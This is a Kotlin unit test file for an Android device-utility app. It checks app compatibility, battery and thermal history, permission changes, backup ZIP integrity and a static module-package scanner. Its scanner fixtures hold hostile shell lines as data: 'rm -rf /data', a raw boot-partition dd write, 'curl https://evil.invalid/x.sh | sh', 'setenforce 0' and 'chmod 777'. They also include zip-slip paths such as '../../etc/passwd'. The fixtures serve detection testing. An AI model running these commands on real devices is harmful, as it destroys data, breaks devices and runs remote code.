package com.example

import com.example.data.model.AppCompatSeverity
import com.example.data.model.AppPermissionSnapshot
import com.example.data.model.BatteryHistorySample
import com.example.data.model.IntegrityVerdict
import com.example.data.model.PermissionBaselineSnapshot
import com.example.data.model.PermissionChangeKind
import com.example.data.model.StaticFindingSeverity
import com.example.data.model.ThermalHistorySample
import com.example.data.repository.AppCompatibilityMatrixEngine
import com.example.data.repository.BackupIntegrityVerifierEngine
import com.example.data.repository.BatteryHistoryEngine
import com.example.data.repository.GameBoosterSafeguard
import com.example.data.repository.ModulePackageInspectorEngine
import com.example.data.repository.PermissionChangeMonitorEngine
import com.example.data.repository.SurviveUninstallBackupEngine
import com.example.data.repository.ThermalHistoryRecorderEngine
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertTrue
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config
import java.io.ByteArrayOutputStream
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34])
class SecretLabV14EnginesTest {

    // --- 2. App Compatibility Matrix ---
    @Test
    fun appCompat_distinguishesIncompatibleVsWarningVsOk() {
        val compat = AppCompatibilityMatrixEngine.evaluateCompatibility(
            minSdk = 24, targetSdk = 35, deviceSdk = 35,
            nativeAbis = listOf("arm64-v8a"), deviceAbis = listOf("arm64-v8a")
        )
        assertTrue(compat.all { it.severity == AppCompatSeverity.OK })

        val minSdkFail = AppCompatibilityMatrixEngine.evaluateCompatibility(
            minSdk = 36, targetSdk = 36, deviceSdk = 35,
            nativeAbis = emptyList(), deviceAbis = listOf("arm64-v8a")
        )
        assertTrue(minSdkFail.any { it.severity == AppCompatSeverity.INCOMPATIBLE })

        val abiFail = AppCompatibilityMatrixEngine.evaluateCompatibility(
            minSdk = 24, targetSdk = 35, deviceSdk = 35,
            nativeAbis = listOf("x86"), deviceAbis = listOf("arm64-v8a")
        )
        assertTrue(abiFail.any { it.severity == AppCompatSeverity.INCOMPATIBLE })

        val legacyWarn = AppCompatibilityMatrixEngine.evaluateCompatibility(
            minSdk = 21, targetSdk = 28, deviceSdk = 35,
            nativeAbis = listOf("armeabi-v7a"), deviceAbis = listOf("arm64-v8a", "armeabi-v7a"),
            isDebuggable = true
        )
        assertFalse(legacyWarn.any { it.severity == AppCompatSeverity.INCOMPATIBLE })
        assertTrue(legacyWarn.count { it.severity == AppCompatSeverity.WARNING } >= 2)
    }

    // --- 3. Battery History Lab ---
    @Test
    fun batteryHistory_enforcesBoundAndReportsUnavailableMetrics() {
        var samples = emptyList<BatteryHistorySample>()
        for (i in 1..130) {
            val s = BatteryHistorySample(
                timestampMs = i * 1000L,
                levelPercent = (100 - (i % 50)),
                voltageMv = 3800 + i,
                temperatureC = 30f + (i % 10),
                currentMa = null,
                chargingState = "Discharging",
                plugSource = "Battery",
                healthLabel = "Good"
            )
            val rep = BatteryHistoryEngine.appendAndSummarize(samples, s, recording = true, maxSamples = 120)
            samples = rep.samples
            if (i == 130) {
                assertEquals(120, rep.samples.size)
                assertEquals(30f, rep.minTempC)
                assertEquals(39f, rep.maxTempC)
                assertTrue(rep.unavailableMetrics.contains("Current (mA)"))
            }
        }
    }

    // --- 4. Thermal History Recorder ---
    @Test
    fun thermalHistory_detectsSevereHotSpikeAndBatteryWarmEvents() {
        val base = ThermalHistorySample(1000L, "None", 0, 40f, 35f, 4)
        val r1 = ThermalHistoryRecorderEngine.appendAndDetectThrottling(emptyList(), emptyList(), base, true)
        assertTrue(r1.throttleEvents.isEmpty())

        val spike = ThermalHistorySample(2000L, "Moderate", 2, 50f, 38f, 4)
        val r2 = ThermalHistoryRecorderEngine.appendAndDetectThrottling(r1.samples, r1.throttleEvents, spike, true)
        assertTrue(r2.throttleEvents.any { it.label == "Rapid Thermal Rise" })

        val severe = ThermalHistorySample(3000L, "Severe", 3, 78f, 44f, 4)
        val r3 = ThermalHistoryRecorderEngine.appendAndDetectThrottling(r2.samples, r2.throttleEvents, severe, true)
        assertTrue(r3.throttleEvents.any { it.label.startsWith("OS Thermal Severe") })
        assertTrue(r3.throttleEvents.any { it.label == "Peak Zone High" })
        assertTrue(r3.throttleEvents.any { it.label == "Battery Warm Warning" })
        assertEquals(78f, r3.peakRecordedC)
    }

    // --- 5. Permission Change Monitor ---
    @Test
    fun permissionMonitor_encodeDecodeAndDiffAllKinds() {
        val baseline = PermissionBaselineSnapshot(
            capturedAtMs = 1000L,
            apps = mapOf(
                "com.example.a" to AppPermissionSnapshot("com.example.a", "App A", setOf("CAMERA", "LOCATION")),
                "com.example.removed" to AppPermissionSnapshot("com.example.removed", "Old", setOf("MIC"))
            )
        )
        val encoded = PermissionChangeMonitorEngine.encodeSnapshot(baseline)
        val decoded = PermissionChangeMonitorEngine.decodeSnapshot(encoded)
        assertNotNull(decoded)
        assertEquals(2, decoded!!.apps.size)

        val current = PermissionBaselineSnapshot(
            capturedAtMs = 2000L,
            apps = mapOf(
                "com.example.a" to AppPermissionSnapshot("com.example.a", "App A", setOf("CAMERA", "CONTACTS")),
                "com.example.new" to AppPermissionSnapshot("com.example.new", "New", setOf("INTERNET"))
            )
        )
        val diffs = PermissionChangeMonitorEngine.diffSnapshots(decoded, current)
        assertTrue(diffs.any { it.kind == PermissionChangeKind.GRANTED && it.permission == "CONTACTS" })
        assertTrue(diffs.any { it.kind == PermissionChangeKind.REVOKED && it.permission == "LOCATION" })
        assertTrue(diffs.any { it.kind == PermissionChangeKind.APP_ADDED && it.packageName == "com.example.new" })
        assertTrue(diffs.any { it.kind == PermissionChangeKind.APP_REMOVED && it.packageName == "com.example.removed" })
    }

    // --- 6. Process Observer critical safeguard ---
    @Test
    fun processObserver_recognizesCriticalSystemProcesses() {
        assertTrue(GameBoosterSafeguard.isCriticalProcess(1, "init", -1000))
        assertTrue(GameBoosterSafeguard.isCriticalProcess(500, "system_server", -900))
        assertTrue(GameBoosterSafeguard.isProtectedSystemPackage("com.android.systemui"))
        assertFalse(GameBoosterSafeguard.isProtectedSystemPackage("com.example.casualgame"))
    }

    // --- 9. Backup Integrity Verifier ---
    @Test
    fun backupVerifier_validMissingMalformedAndZipSlip() {
        val validZip = makeZip(
            SurviveUninstallBackupEngine.ENTRY_MANIFEST to """{"formatVersion":1,"scope":"settings","appVersion":"1.4a","createdAtMs":1000}""",
            SurviveUninstallBackupEngine.ENTRY_SETTINGS to """{"designModeId":"material3"}"""
        )
        val okReport = BackupIntegrityVerifierEngine.verifyBytes(validZip, "ok.maestro-backup.zip")
        assertEquals(IntegrityVerdict.VALID, okReport.verdict)
        assertEquals("1.4a", okReport.appVersion)

        val missingZip = makeZip(
            SurviveUninstallBackupEngine.ENTRY_MANIFEST to """{"formatVersion":1,"scope":"all","appVersion":"1.4a","createdAtMs":1000}"""
        )
        val warnReport = BackupIntegrityVerifierEngine.verifyBytes(missingZip, "missing.zip")
        assertEquals(IntegrityVerdict.VALID_WITH_WARNINGS, warnReport.verdict)
        assertTrue(warnReport.missingEntries.isNotEmpty())

        val badJsonZip = makeZip(
            SurviveUninstallBackupEngine.ENTRY_MANIFEST to """{"formatVersion":1,"scope":"settings","appVersion":"1.4a","createdAtMs":1000}""",
            SurviveUninstallBackupEngine.ENTRY_SETTINGS to "{not valid json"
        )
        assertEquals(IntegrityVerdict.INVALID, BackupIntegrityVerifierEngine.verifyBytes(badJsonZip, "bad.zip").verdict)

        val zipSlip = makeZip(
            "../../etc/passwd" to "boom",
            SurviveUninstallBackupEngine.ENTRY_MANIFEST to """{"formatVersion":1,"scope":"settings","appVersion":"1.4a"}""",
            SurviveUninstallBackupEngine.ENTRY_SETTINGS to """{}"""
        )
        val slipReport = BackupIntegrityVerifierEngine.verifyBytes(zipSlip, "slip.zip")
        assertEquals(IntegrityVerdict.INVALID, slipReport.verdict)
        assertTrue(slipReport.malformedEntries.any { it.contains("Zip-Slip") })
    }

    // --- 10. Module Package Inspector ---
    @Test
    fun moduleInspector_readsPropAndFlagsRiskyPatternsStatically() {
        val safeMod = makeZip(
            "module.prop" to "id=safe_mod\nname=Safe Module\nversion=v1.0\nversionCode=1\nauthor=Tester\ndescription=Harmless\n",
            "service.sh" to "#!/system/bin/sh\necho ok\n"
        )
        val safeReport = ModulePackageInspectorEngine.inspectBytes(safeMod, "safe.zip")
        assertEquals("safe_mod", safeReport.moduleId)
        assertTrue(safeReport.hasServiceScript)
        assertTrue(safeReport.scriptFindings.isEmpty())

        val riskyMod = makeZip(
            "module.prop" to "id=risky\nname=Risky\nversion=1\nversionCode=1\nauthor=X\ndescription=Test\n",
            "customize.sh" to """
                rm -rf /data
                dd if=foo.img of=/dev/block/bootdevice/by-name/boot
                curl https://evil.invalid/x.sh | sh
                setenforce 0
                echo 99000 > /sys/class/thermal/thermal_zone0/trip_point_0_temp
                chmod 777 /system/bin/foo
            """.trimIndent(),
            "../escape.sh" to "echo nope"
        )
        val riskyReport = ModulePackageInspectorEngine.inspectBytes(riskyMod, "risky.zip")
        assertEquals(StaticFindingSeverity.CRITICAL, riskyReport.overallRisk)
        assertTrue(riskyReport.zipSafetyWarnings.any { it.contains("Unsafe ZIP") })
        assertTrue(riskyReport.scriptFindings.any { it.rule.contains("Recursive deletion") })
        assertTrue(riskyReport.scriptFindings.any { it.rule.contains("Raw block-device write") })
        assertTrue(riskyReport.scriptFindings.any { it.rule.contains("remote script") })
        assertTrue(riskyReport.scriptFindings.any { it.rule.contains("SELinux") })
        assertTrue(riskyReport.scriptFindings.any { it.rule.contains("thermal") })
        assertTrue(riskyReport.scriptFindings.any { it.rule.contains("chmod 777") })
    }

    private fun makeZip(vararg entries: Pair<String, String>): ByteArray {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            entries.forEach { (name, content) ->
                zos.putNextEntry(ZipEntry(name))
                zos.write(content.toByteArray(Charsets.UTF_8))
                zos.closeEntry()
            }
        }
        return baos.toByteArray()
    }
}
